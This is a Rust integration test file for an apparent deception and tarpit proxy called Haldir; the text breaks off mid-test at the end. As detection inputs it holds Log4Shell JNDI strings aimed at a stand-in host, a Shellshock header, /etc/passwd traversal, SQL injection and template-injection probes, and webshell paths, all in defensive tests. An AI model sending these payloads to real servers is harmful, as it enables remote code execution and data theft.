use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::Router;
use axum::http::StatusCode;
use axum::routing::get;
use haldir_core::{
    CanaryEngine, CanaryId, CanaryKind, DEFAULT_HTTP_BEARER_SCOPE, DeploymentMode,
    EnforcementAction, EnforcementCommand, HaldirConfig, KeyRing, MazeTemplate,
};
use haldir_enforce::{BanTable, HEADER_SIGNATURE_256, compute_hmac_sha256_header};
use haldir_http::{HaldirHttpServer, HttpDeps, HttpServerConfig};
use haldir_storage::SqliteStore;
use ipnet::IpNet;
use serde_json::{Value, json};
use tempfile::TempDir;
use tokio::net::TcpListener;
use tokio::sync::watch;

const NODE_SECRET: [u8; 32] = [0x51; 32];
const CANARY_SECRET: [u8; 32] = [0x8B; 32];
const INGEST_SECRET: &[u8] = b"haldir-v020-hardening-test-secret";

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("clock after epoch")
        .as_millis() as u64
}

fn base_policy(mode: DeploymentMode, allowlist: Vec<IpNet>) -> HaldirConfig {
    let mut cfg = HaldirConfig {
        mode,
        shadow_mode: false,
        allowlist_cidrs: allowlist,
        inline_decision_timeout_ms: 50,
        trusted_proxies: vec!["127.0.0.1/8".parse::<IpNet>().expect("parse trusted cidr")],
        ..HaldirConfig::default()
    };
    cfg.http.listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.admin_listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.allowed_origin = "http://127.0.0.1".to_owned();
    cfg.http.inline_proxy_permits = 16;
    cfg.http.tarpit_permits = 16;
    cfg.llm.enabled = false;
    cfg
}

fn make_deps(
    allowlist: Vec<IpNet>,
    engine: CanaryEngine,
    store: Option<SqliteStore>,
    ingest_secret: Option<Vec<u8>>,
) -> (HttpDeps, Arc<BanTable>) {
    let ban_table = Arc::new(BanTable::new(allowlist));
    let deps = HttpDeps {
        ban_table: Arc::clone(&ban_table),
        canary_engine: Arc::new(engine),
        store,
        llm: None,
        ingest_secret,
        node_secret: NODE_SECRET,
        metrics_renderer: None,
    };
    (deps, ban_table)
}

async fn spawn_upstream() -> (SocketAddr, Arc<AtomicUsize>, watch::Sender<bool>) {
    let hits = Arc::new(AtomicUsize::new(0));
    let app = Router::new()
        .route(
            "/{*path}",
            get({
                let h = Arc::clone(&hits);
                move || {
                    let h = Arc::clone(&h);
                    async move {
                        h.fetch_add(1, Ordering::SeqCst);
                        (StatusCode::OK, "real-upstream-ok")
                    }
                }
            }),
        )
        .route(
            "/",
            get({
                let h = Arc::clone(&hits);
                move || {
                    let h = Arc::clone(&h);
                    async move {
                        h.fetch_add(1, Ordering::SeqCst);
                        (StatusCode::OK, "real-upstream-ok")
                    }
                }
            }),
        );
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind upstream");
    let addr = listener.local_addr().expect("upstream addr");
    let (tx, mut rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async move {
                let _ = rx.changed().await;
            })
            .await;
    });
    (addr, hits, tx)
}

#[tokio::test]
async fn test_forward_auth_null_byte_400_and_invalid_percent_cannot_bypass_scans() {
    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let bearer_canary = engine.mint_stateless(
        CanaryKind::BearerToken,
        CanaryId([0x91; 8]),
        DEFAULT_HTTP_BEARER_SCOPE,
    );

    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.exploit_traps = true;

    let (deps, _) = make_deps(Vec::new(), engine, None, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shutdown_rx));

    let client = reqwest::Client::new();

    // 1. /%00/ ALWAYS returns 400 Bad Request (never fails open).
    let null_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.10")
        .header("X-Forwarded-Uri", "/%00/admin")
        .send()
        .await
        .expect("null byte check");
    assert_eq!(null_resp.status(), StatusCode::BAD_REQUEST);

    // 2. /%zz + Log4Shell UA still triggers tarpit (no fail-open bypass of exploit traps).
    let jndi_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.11")
        .header("X-Forwarded-Uri", "/%zz")
        .header("User-Agent", "${jndi:ldap://192.0.2.1/bypass}")
        .send()
        .await
        .expect("invalid pct + jndi");
    assert_eq!(jndi_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(jndi_resp.headers().get("x-haldir-decision").expect("decision"), "tarpit");
    assert_eq!(jndi_resp.headers().get("x-haldir-action").expect("action"), "tarpit");

    // 3. /%zz + Bearer canary still triggers hard block (no fail-open bypass of header canaries).
    let canary_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.12")
        .header("X-Forwarded-Uri", "/%zz")
        .header("Authorization", format!("Bearer {bearer_canary}"))
        .send()
        .await
        .expect("invalid pct + bearer canary");
    assert_eq!(canary_resp.status(), StatusCode::FORBIDDEN);
    assert_eq!(canary_resp.headers().get("x-haldir-decision").expect("decision"), "block");

    // 4. Clean /%zz still fails open cleanly to 200 OK allow.
    let clean_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.13")
        .header("X-Forwarded-Uri", "/%zz")
        .send()
        .await
        .expect("clean invalid pct");
    assert_eq!(clean_resp.status(), StatusCode::OK);
    assert_eq!(clean_resp.headers().get("x-haldir-decision").expect("decision"), "allow");

    let _ = shutdown_tx.send(true);
    serve_task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_nat_safe_log4shell_ua_swap_and_shellshock_referer_drop_stay_trapped() {
    // Part A: forward_auth mode with nat_safe_inline_blocking = true.
    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.nat_safe_inline_blocking = true;
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.exploit_traps = true;
    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, _) = make_deps(Vec::new(), engine, None, None);

    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shutdown_rx));
    let client = reqwest::Client::new();

    // Log4Shell in User-Agent -> escalates to IP ban so UA swap to Mozilla/5.0 STILL hits tarpit.
    let jndi_1 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.21")
        .header("X-Forwarded-Uri", "/api/search")
        .header("User-Agent", "${jndi:ldap://192.0.2.1/ua}")
        .send()
        .await
        .expect("jndi req 1");
    assert_eq!(jndi_1.status(), StatusCode::FORBIDDEN);
    assert_eq!(jndi_1.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let jndi_2 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.21")
        .header("X-Forwarded-Uri", "/api/home")
        .header("User-Agent", "Mozilla/5.0")
        .send()
        .await
        .expect("jndi req 2 with Mozilla UA");
    assert_eq!(jndi_2.status(), StatusCode::FORBIDDEN);
    assert_eq!(jndi_2.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    // Shellshock in Referer -> stays session-scoped; dropping Referer with same UA STILL hits tarpit,
    // while a clean NAT neighbor behind the same IP with a different UA remains allowed.
    let ss_1 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", "/cgi-bin/status")
        .header("User-Agent", "SharedClient/1.0")
        .header("Referer", "() { :; }; echo pwn")
        .send()
        .await
        .expect("shellshock req 1");
    assert_eq!(ss_1.status(), StatusCode::FORBIDDEN);
    assert_eq!(ss_1.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let ss_2 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", "/api/home")
        .header("User-Agent", "SharedClient/1.0")
        .send()
        .await
        .expect("shellshock req 2 without Referer");
    assert_eq!(ss_2.status(), StatusCode::FORBIDDEN);
    assert_eq!(ss_2.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let nat_neighbor = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", "/api/home")
        .header("User-Agent", "CleanNeighbor/2.0")
        .send()
        .await
        .expect("clean NAT neighbor");
    assert_eq!(nat_neighbor.status(), StatusCode::OK);
    assert_eq!(nat_neighbor.headers().get("x-haldir-decision").expect("decision"), "allow");

    let _ = shutdown_tx.send(true);
    serve_task.await.expect("join").expect("serve");

    // Part B: inline mode with nat_safe_inline_blocking = true also prevents UA-swap bypass.
    let (upstream_addr, hits, upstream_tx) = spawn_upstream().await;
    let mut inline_policy = base_policy(DeploymentMode::Inline, Vec::new());
    inline_policy.nat_safe_inline_blocking = true;
    inline_policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    inline_policy.http.exploit_traps = true;
    let mut inline_cfg = HttpServerConfig::new(inline_policy);
    inline_cfg.tarpit_chunk_delay = Duration::ZERO;
    inline_cfg.tarpit_max_chunks = 4;

    let inline_engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (inline_deps, _) = make_deps(Vec::new(), inline_engine, None, None);
    let inline_server = HaldirHttpServer::bind(inline_cfg, inline_deps).expect("bind inline");
    let proxy_addr = inline_server.local_addr();
    let (inline_shut_tx, inline_shut_rx) = watch::channel(false);
    let inline_task = tokio::spawn(inline_server.serve(inline_shut_rx));

    let inline_1 = client
        .get(format!("http://{proxy_addr}/api/search"))
        .header("X-Forwarded-For", "198.51.100.23")
        .header("User-Agent", "${jndi:ldap://192.0.2.1/inline}")
        .send()
        .await
        .expect("inline jndi 1");
    assert_eq!(inline_1.status(), StatusCode::OK);
    assert!(inline_1.text().await.expect("decoy").contains("AKIA"));

    let inline_2 = client
        .get(format!("http://{proxy_addr}/api/home"))
        .header("X-Forwarded-For", "198.51.100.23")
        .header("User-Agent", "Mozilla/5.0")
        .send()
        .await
        .expect("inline jndi 2 swapped UA");
    assert_eq!(inline_2.status(), StatusCode::OK);
    let inline_2_body = inline_2.text().await.expect("tarpit body");
    assert!(!inline_2_body.contains("real-upstream-ok"));
    assert_eq!(hits.load(Ordering::SeqCst), 0);

    let _ = inline_shut_tx.send(true);
    let _ = upstream_tx.send(true);
    inline_task.await.expect("join inline").expect("serve inline");
}

#[tokio::test]
async fn test_new_v020_exploit_classes_expanded_headers_guarded_routes_and_stealth_headers() {
    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.exploit_traps = true;
    policy.http.maze_template = MazeTemplate::Wordpress;
    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_chunk_delay = Duration::ZERO;
    cfg.tarpit_max_chunks = 4;

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, ban_table) = make_deps(Vec::new(), engine, None, None);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind");
    let local_addr = server.local_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shutdown_rx));
    let client = reqwest::Client::new();

    type ExploitCase<'a> = (&'a str, &'a str, &'a str, Option<(&'a str, &'a str)>);
    let cases: [ExploitCase<'_>; 8] = [
        ("lfi", "/../../etc/passwd", "/files?path=../../etc/passwd", None),
        ("sqli_sleep", "/?id=1+AND+SLEEP(5)", "/?id=1+AND+SLEEP(5)", None),
        ("ssti", "/?q={{7*7}}", "/?q={{7*7}}", None),
        ("webshell_alfa", "/alfa.php", "/alfa.php", None),
        ("webshell_git", "/.git/config", "/.git/config", None),
        ("webshell_yaml", "/config.yaml", "/config.yaml", None),
        (
            "double_encoded_jndi",
            "/api/search",
            "/api/search",
            Some(("User-Agent", "%2524%257Bjndi%253Aldap%253A%252F%252F192.0.2.1%252Fa%257D")),
        ),
        (
            "expanded_xfh_jndi",
            "/api/search",
            "/api/search",
            Some(("X-Forwarded-Host", "${jndi:ldap://192.0.2.1/xfh}")),
        ),
    ];

    for (idx, (label, check_uri, decoy_uri, extra_hdr)) in cases.iter().enumerate() {
        let ip = format!("198.51.100.{}", 30 + idx);
        let mut check_req = client
            .get(format!("http://{check_addr}/_haldir/check"))
            .header("X-Forwarded-For", &ip)
            .header("X-Forwarded-Uri", *check_uri);
        if let Some((k, v)) = extra_hdr {
            check_req = check_req.header(*k, *v);
        }
        let check_resp = check_req.send().await.expect("check exploit");
        assert_eq!(check_resp.status(), StatusCode::FORBIDDEN, "expected tarpit for {label}");
        assert_eq!(
            check_resp.headers().get("x-haldir-decision").expect("decision"),
            "tarpit",
            "expected tarpit decision for {label}"
        );

        let mut decoy_req = client
            .get(format!("http://{local_addr}{decoy_uri}"))
            .header("X-Forwarded-For", &ip);
        if let Some((k, v)) = extra_hdr {
            decoy_req = decoy_req.header(*k, *v);
        }
        let decoy_resp = decoy_req.send().await.expect("decoy response");
        assert_eq!(decoy_resp.status(), StatusCode::OK, "expected 200 decoy for {label}");
        let body = decoy_resp.text().await.expect("decoy body");
        // Each gets what it was after, in the format that this has.
        let wanted = match *label {
            "lfi" => "root:x:0:0:",
            "webshell_git" => "[core]",
            "webshell_alfa" => "<form",
            "sqli_sleep" => "\"$2y$",
            _ => "AKIA",
        };
        assert!(body.contains(wanted), "{label}: {body}");
    }

    // Whoever is in the tarpit finds the file with the keys as before, and at every other address the maze.
    let env = client.get(format!("http://{local_addr}/.env")).header("X-Forwarded-For", "198.51.100.30").send().await.expect("env");
    assert_eq!((env.status(), env.headers()["cache-control"].to_str().expect("text")), (StatusCode::OK, "no-store"));
    assert!(env.text().await.expect("env").contains("AKIA"));
    let resp = client
        .get(format!("http://{local_addr}/openapi.json"))
        .header("X-Forwarded-For", "198.51.100.30")
        .send()
        .await
        .expect("tarpitted standalone route");
    assert_eq!(resp.status(), StatusCode::OK);
    for (name, value) in [("cache-control", "no-store"), ("x-robots-tag", "noindex, nofollow")] { assert_eq!(resp.headers()[name], value); }
    // The front page names its API, as that of every WordPress does.
    let front = client.get(format!("http://{local_addr}/")).header("X-Forwarded-For", "198.51.100.30").send().await.expect("front page");
    let link = front.headers()["link"].to_str().expect("text").to_owned();
    assert!(link.ends_with("/wp-json/>; rel=\"https://api.w.org/\""), "{link}");
    let body = front.text().await.expect("maze body");
    assert!(body.contains("content=\"WordPress "), "expected the WordPress of the maze, got: {body}");

    // Hard-dropped IP receives 403 Forbidden on /.env, /.git/config, and /openapi.json.
    let dropped_ip: IpAddr = "198.51.100.98".parse().expect("parse ip");
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp { ip: dropped_ip, ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    for path in ["/.env", "/.git/config", "/openapi.json"] {
        let resp = client
            .get(format!("http://{local_addr}{path}"))
            .header("X-Forwarded-For", "198.51.100.98")
            .send()
            .await
            .expect("dropped standalone route");
        assert_eq!(resp.status(), StatusCode::FORBIDDEN, "expected 403 for dropped IP on {path}");
    }

    let _ = shutdown_tx.send(true);
    serve_task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_forward_auth_bait_follow_writes_exactly_one_audit_event_and_canary_trip() {
    let dir = TempDir::new().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("dedup.db")).expect("open sqlite");

    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.nat_safe_inline_blocking = true;
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.inject_web_canaries = true;
    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_chunk_delay = Duration::ZERO;
    cfg.tarpit_max_chunks = 4;

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, _) = make_deps(Vec::new(), engine, Some(store.clone()), None);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind");
    let local_addr = server.local_addr();
    let admin_addr = server.admin_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shutdown_rx));
    let client = reqwest::Client::new();

    let snippet: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bait-snippet"))
        .send()
        .await
        .expect("get bait snippet")
        .json()
        .await
        .expect("parse snippet");
    let audit_path = snippet["audit_path"].as_str().expect("audit_path").to_owned();

    // Hop 1 (:9091 check) trips the bait canary -> tarpit.
    let hop1 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.55")
        .header("X-Forwarded-Uri", &audit_path)
        .header("User-Agent", "AuditBot/1.0")
        .send()
        .await
        .expect("hop 1 check");
    assert_eq!(hop1.status(), StatusCode::FORBIDDEN);
    assert_eq!(hop1.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    // Hop 2 (:8080 tarpit target) serves maze WITHOUT duplicating canary_trips or audit_events.
    let hop2 = client
        .get(format!("http://{local_addr}{audit_path}"))
        .header("X-Forwarded-For", "198.51.100.55")
        .header("User-Agent", "AuditBot/1.0")
        .send()
        .await
        .expect("hop 2 tarpit");
    assert_eq!(hop2.status(), StatusCode::OK);
    let _ = hop2.text().await.expect("hop 2 body");

    let mut counts = store.count_rows_async().await.expect("count rows");
    for _ in 0..20 {
        if counts.audit_events >= 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
        counts = store.count_rows_async().await.expect("count rows");
    }
    tokio::time::sleep(Duration::from_millis(60)).await;
    counts = store.count_rows_async().await.expect("final count rows");
    assert_eq!(counts.audit_events, 1, "expected exactly 1 audit_events row, got {}", counts.audit_events);
    assert_eq!(counts.canary_trips, 1, "expected exactly 1 canary_trips row, got {}", counts.canary_trips);

    let _ = shutdown_tx.send(true);
    serve_task.await.expect("join").expect("serve");
    store.close_async().await.expect("close sqlite");
}

#[tokio::test]
async fn test_health_probes_admin_ops_isolation_hmac_unban_and_check_schema_ref() {
    let dir = TempDir::new().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("admin_ops.db")).expect("open sqlite");
    let allowlist: Vec<IpNet> = vec!["10.88.0.0/16".parse().expect("allowlist cidr")];

    let mut policy = base_policy(DeploymentMode::ForwardAuth, allowlist.clone());
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.inject_web_canaries = true;

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, _) = make_deps(
        allowlist,
        engine,
        Some(store.clone()),
        Some(INGEST_SECRET.to_vec()),
    );
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let admin_addr = server.admin_addr();
    let check_addr = server.check_addr().expect("check_addr");
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shutdown_rx));
    let client = reqwest::Client::new();

    // 1. /healthz & /readyz work on BOTH data-plane check and control-plane admin listeners.
    for addr in [check_addr, admin_addr] {
        let hz = client.get(format!("http://{addr}/healthz")).send().await.expect("healthz");
        assert_eq!(hz.status(), StatusCode::OK);
        let hz_json: Value = hz.json().await.expect("healthz json");
        assert_eq!(hz_json["status"], "ok");

        let rz = client.get(format!("http://{addr}/readyz")).send().await.expect("readyz");
        assert_eq!(rz.status(), StatusCode::OK);
        let rz_json: Value = rz.json().await.expect("readyz json");
        assert_eq!(rz_json["status"], "ready");
    }

    // 2. Admin endpoints MUST return 404 on data-plane check listener.
    assert_eq!(
        client.get(format!("http://{check_addr}/_haldir/admin/bans")).send().await.expect("check bans").status(),
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        client
            .post(format!("http://{check_addr}/_haldir/admin/unban"))
            .header("Content-Type", "application/json")
            .body(r#"{"ip":"198.51.100.80"}"#)
            .send()
            .await
            .expect("check unban")
            .status(),
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        client.get(format!("http://{check_addr}/_haldir/admin/bait-snippet")).send().await.expect("check snippet").status(),
        StatusCode::NOT_FOUND
    );

    // 3. GET /_haldir/admin/bait-snippet returns live stealth path, comment, Link & X-Request-Id metadata.
    let expected_prefix = format!("{}/", haldir_core::derive_stealth_bait_prefix(&NODE_SECRET, None));
    let snippet_resp = client
        .get(format!("http://{admin_addr}/_haldir/admin/bait-snippet"))
        .send()
        .await
        .expect("admin bait snippet");
    assert_eq!(snippet_resp.status(), StatusCode::OK);
    let snippet: Value = snippet_resp.json().await.expect("snippet json");
    let audit_path = snippet["audit_path"].as_str().expect("audit_path").to_owned();
    let html_comment = snippet["html_comment"].as_str().expect("html_comment");
    assert!(audit_path.starts_with(&expected_prefix), "bad audit_path: {audit_path}");
    assert!(!audit_path.contains("/_internal/audit/"));
    assert!(html_comment.starts_with("<!-- ") && html_comment.contains(&audit_path));
    assert!(!html_comment.contains("build-ref"));
    assert!(!html_comment.to_ascii_lowercase().contains("haldir"));
    assert_eq!(snippet["header_name"], "Link");
    assert_eq!(snippet["header_value"], haldir_core::format_stealth_link_header(haldir_core::stealth_link_rel(&NODE_SECRET), &audit_path));
    assert_eq!(snippet["request_id_header"], "X-Request-Id");

    // 4. /_haldir/check attaches polymorphic Link + X-Request-Id for non-allowlisted clients (omitted for allowlist).
    let allow_non_listed = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.80")
        .header("X-Forwarded-Uri", "/api/items")
        .send()
        .await
        .expect("check non-allowlisted");
    assert_eq!(allow_non_listed.status(), StatusCode::OK);
    assert!(!allow_non_listed.headers().contains_key("x-api-schema-ref"));
    assert!(!allow_non_listed.headers().contains_key("x-request-trace"));
    let check_link = allow_non_listed
        .headers()
        .get("link")
        .and_then(|v| v.to_str().ok())
        .expect("Link header on /_haldir/check");
    assert!(
        check_link.starts_with(&format!("<{expected_prefix}"))
            && check_link.ends_with(&format!(">; rel=\"{}\"", haldir_core::stealth_link_rel(&NODE_SECRET))),
        "unexpected check Link header: {check_link}"
    );
    assert!(allow_non_listed.headers().contains_key("x-request-id"));

    let allow_listed = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "10.88.1.1")
        .header("X-Forwarded-Uri", "/api/items")
        .send()
        .await
        .expect("check allowlisted");
    assert_eq!(allow_listed.status(), StatusCode::OK);
    assert!(!allow_listed.headers().contains_key("link"));
    assert!(!allow_listed.headers().contains_key("x-request-id"));

    // 5. Trip bait -> visible in /_haldir/admin/bans and persisted in SQLite.
    let trip = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.80")
        .header("X-Forwarded-Uri", &audit_path)
        .send()
        .await
        .expect("trip bait");
    assert_eq!(trip.status(), StatusCode::FORBIDDEN);
    assert_eq!(trip.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let mut active_db = store.list_active_enforcements_async(now_ms(), 10).await.expect("list db");
    for _ in 0..20 {
        if !active_db.is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
        active_db = store.list_active_enforcements_async(now_ms(), 10).await.expect("list db");
    }
    assert!(!active_db.is_empty(), "expected persisted enforcement row in SQLite");

    let bans_before: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bans"))
        .send()
        .await
        .expect("list bans")
        .json()
        .await
        .expect("bans json");
    assert_eq!(bans_before["count"], 1);
    let bans_arr = bans_before["bans"].as_array().expect("bans array");
    assert!(bans_arr[0]["target"].as_str().expect("target").contains("198.51.100.80"));
    assert_eq!((&bans_arr[0]["verdict"], &bans_arr[0]["allowlisted"]), (&json!("tarpit"), &json!(false)));

    // 6. POST /_haldir/admin/unban enforces HMAC & deny_unknown_fields, then unbans memory + SQLite.
    let unban_body = serde_json::to_vec(&json!({ "ip": "198.51.100.80" })).expect("unban body");
    let bad_sig = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, "sha256=0000")
        .body(unban_body.clone())
        .send()
        .await
        .expect("unban bad sig");
    assert_eq!(bad_sig.status(), StatusCode::UNAUTHORIZED);

    let extra_body = serde_json::to_vec(&json!({ "ip": "198.51.100.80", "extra": 1 })).expect("extra");
    let extra_sig = compute_hmac_sha256_header(INGEST_SECRET, &extra_body).expect("sign extra");
    let extra_resp = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, extra_sig)
        .body(extra_body)
        .send()
        .await
        .expect("unban unknown field");
    assert_eq!(extra_resp.status(), StatusCode::BAD_REQUEST);

    let valid_sig = compute_hmac_sha256_header(INGEST_SECRET, &unban_body).expect("sign unban");
    let unban_resp = client
        .post(format!("http://{admin_addr}/_haldir/admin/unban"))
        .header("Content-Type", "application/json")
        .header(HEADER_SIGNATURE_256, valid_sig)
        .body(unban_body)
        .send()
        .await
        .expect("unban valid");
    assert_eq!(unban_resp.status(), StatusCode::OK);
    let unban_json: Value = unban_resp.json().await.expect("unban json");
    assert_eq!(unban_json["status"], "unbanned");
    assert_eq!(unban_json["ip"], "198.51.100.80");
    assert!(unban_json["memory_removed"].as_u64().expect("mem") >= 1);
    assert!(unban_json["storage_removed"].as_u64().expect("db") >= 1);

    // 7. Live check immediately restores 200 allow, /admin/bans is empty, and SQLite row is gone.
    let restored = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.80")
        .header("X-Forwarded-Uri", "/api/items")
        .send()
        .await
        .expect("restored check");
    assert_eq!(restored.status(), StatusCode::OK);
    assert_eq!(restored.headers().get("x-haldir-decision").expect("decision"), "allow");

    let bans_after: Value = client
        .get(format!("http://{admin_addr}/_haldir/admin/bans"))
        .send()
        .await
        .expect("list bans after")
        .json()
        .await
        .expect("bans after json");
    assert_eq!(bans_after["count"], 0);
    let db_after = store.list_active_enforcements_async(now_ms(), 10).await.expect("db after");
    assert!(db_after.is_empty(), "expected SQLite enforcement row removed after unban");

    let _ = shutdown_tx.send(true);
    serve_task.await.expect("join").expect("serve");
    store.close_async().await.expect("close sqlite");

    // 8. Without ingest_secret, loopback POST /_haldir/admin/unban is permitted.
    let loop_policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    let loop_engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (loop_deps, _) = make_deps(Vec::new(), loop_engine, None, None);
    let loop_server = HaldirHttpServer::bind(HttpServerConfig::new(loop_policy), loop_deps)
        .expect("bind loopback admin");
    let loop_admin = loop_server.admin_addr();
    let (loop_shut_tx, loop_shut_rx) = watch::channel(false);
    let loop_task = tokio::spawn(loop_server.serve(loop_shut_rx));

    let loop_unban = client
        .post(format!("http://{loop_admin}/_haldir/admin/unban"))
        .json(&json!({ "ip": "198.51.100.81" }))
        .send()
        .await
        .expect("loopback unban");
    assert_eq!(loop_unban.status(), StatusCode::OK);

    let _ = loop_shut_tx.send(true);
    loop_task.await.expect("join loop").expect("serve loop");
}

#[tokio::test]
async fn test_inline_mode_negotiates_identity_for_gzip_backends_and_synthesizes_sitemap() {
    let app = Router::new()
        .route(
            "/app",
            get(|headers: axum::http::HeaderMap| async move {
                let accepts_gzip = headers
                    .get("accept-encoding")
                    .and_then(|v| v.to_str().ok())
                    .is_some_and(|v| v.contains("gzip"));
                if accepts_gzip {
                    (
                        StatusCode::OK,
                        [
                            ("content-type", "text/html; charset=utf-8"),
                            ("content-encoding", "gzip"),
                        ],
                        "simulated-gzip-payload",
                    )
                } else {
                    (
                        StatusCode::OK,
                        [
                            ("content-type", "text/html; charset=utf-8"),
                            ("x-upstream-encoding", "identity"),
                        ],
                        "<html><body><h1>Any Backend App</h1></body></html>",
                    )
                }
            }),
        )
        .route(
            "/sitemap.xml",
            get(|| async { (StatusCode::NOT_FOUND, "not found") }),
        );
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind upstream");
    let upstream_addr = listener.local_addr().expect("upstream addr");
    let (up_tx, mut up_rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async move {
                let _ = up_rx.changed().await;
            })
            .await;
    });

    let mut policy = base_policy(DeploymentMode::Inline, Vec::new());
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.inject_web_canaries = true;
    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, _) = make_deps(Vec::new(), engine, None, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind inline");
    let local_addr = server.local_addr();
    let (shut_tx, shut_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shut_rx));

    let client = reqwest::Client::new();
    // Client advertises gzip/br, yet Haldir requests identity from local upstream so ANY
    // compressed backend (WordPress/Next.js/Express/FastAPI/Spring) receives HTML bait!
    let resp = client
        .get(format!("http://{local_addr}/app"))
        .header("X-Forwarded-For", "198.51.100.90")
